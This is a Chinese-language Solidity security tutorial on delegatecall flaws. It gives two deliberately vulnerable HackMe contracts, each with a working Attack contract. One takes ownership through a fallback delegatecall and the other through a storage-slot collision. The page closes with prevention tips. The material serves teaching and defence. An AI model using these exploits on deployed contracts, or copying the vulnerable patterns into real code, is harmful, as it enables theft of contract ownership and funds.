---
title: Delegatecall 漏洞
version: 0.8.26
description: 利用 delegatecall 的攻擊範例 — 儲存佈局衝突與權限提升
keywords: [hack, 安全, delegatecall, 儲存, storage, 漏洞, 攻擊]
cyfrinLink: https://www.cyfrin.io/glossary/delegatecall-hack-solidity-code-example
---

### 漏洞原理

`delegatecall` 使用不當或理解錯誤可能導致災難性的後果。使用 `delegatecall` 時必須牢記兩件事：

1. `delegatecall` 保留呼叫者的上下文（儲存、呼叫者位址等）
2. 呼叫 `delegatecall` 的合約和被呼叫的合約必須有**相同的儲存佈局**

#### 範例一：透過 delegatecall 篡改 owner

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// 函式庫合約：任何人都可以呼叫 pwn() 將自己設為 owner
contract Lib {
    address public owner;

    function pwn() public {
        owner = msg.sender; // 寫入的是 HackMe 合約的 slot 0！
    }
}

// 有漏洞的合約：透過 delegatecall 呼叫 Lib
contract HackMe {
    address public owner; // slot 0 — 與 Lib.owner 相同位置
    Lib public lib;       // slot 1

    constructor(Lib _lib) {
        owner = msg.sender;
        lib = Lib(_lib);
    }

    fallback() external payable {
        // 漏洞：delegatecall 到 Lib，Lib 的 pwn() 會修改 slot 0
        address(lib).delegatecall(msg.data);
    }
}

// 攻擊合約
contract Attack {
    address public hackMe;

    constructor(address _hackMe) {
        hackMe = _hackMe;
    }

    function attack() public {
        // 透過 fallback → delegatecall 呼叫 Lib.pwn()
        // pwn() 會將 HackMe.owner 改為攻擊者
        hackMe.call(abi.encodeWithSignature("pwn()"));
    }
}
```

#### 範例二：儲存槽衝突導致的攻擊

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// 函式庫合約：變數順序與 HackMe 不同！
contract Lib {
    uint256 public someNumber; // slot 0

    function doSomething(uint256 _num) public {
        someNumber = _num; // 寫入 slot 0
    }
}

// HackMe：儲存佈局與 Lib 不同！
contract HackMe {
    address public lib;        // slot 0
    address public owner;      // slot 1
    uint256 public someNumber; // slot 2

    constructor(address _lib) {
        lib = _lib;
        owner = msg.sender;
    }

    function doSomething(uint256 _num) public {
        // Lib.doSomething 會寫入 Lib 的 slot 0（someNumber）
        // 但 delegatecall 會將這個寫入應用到 HackMe 的 slot 0（lib）！
        lib.delegatecall(abi.encodeWithSignature("doSomething(uint256)", _num));
    }
}

// 攻擊合約：利用儲存槽衝突
contract Attack {
    address public lib;        // slot 0 — 攻擊合約的 slot 0 對齊 HackMe 的 slot 0
    address public owner;      // slot 1 — 對齊 HackMe 的 owner
    uint256 public someNumber; // slot 2

    HackMe public hackMe;

    constructor(HackMe _hackMe) {
        hackMe = HackMe(_hackMe);
    }

    function attack() public {
        // 第一步：將自己的位址作為攻擊合約位址傳入
        // HackMe.doSomething → delegatecall → Lib.doSomething(_num)
        // 寫入 HackMe 的 slot 0 = address(this)
        hackMe.doSomething(uint256(uint160(address(this))));
        // 第二步：再呼叫一次 Lib.doSomething(1)
        // 此時 HackMe 的 lib 已被改為攻擊合約位址
        // delegatecall 到攻擊合約的 doSomething，將 owner 設為 msg.sender
        hackMe.doSomething(1);
    }

    // 作為假函式庫時被 delegatecall 的入口
    function doSomething(uint256 _num) public {
        owner = msg.sender; // 寫入 HackMe 的 slot 1 = owner
    }
}
```

### 防範技巧

- 使用無狀態的函式庫（`Library`），避免在函式庫中宣告狀態變數
- 確保呼叫 `delegatecall` 的合約和被呼叫的合約儲存佈局完全相同
- 優先使用 `call` 而非 `delegatecall`，除非你完全理解其影響
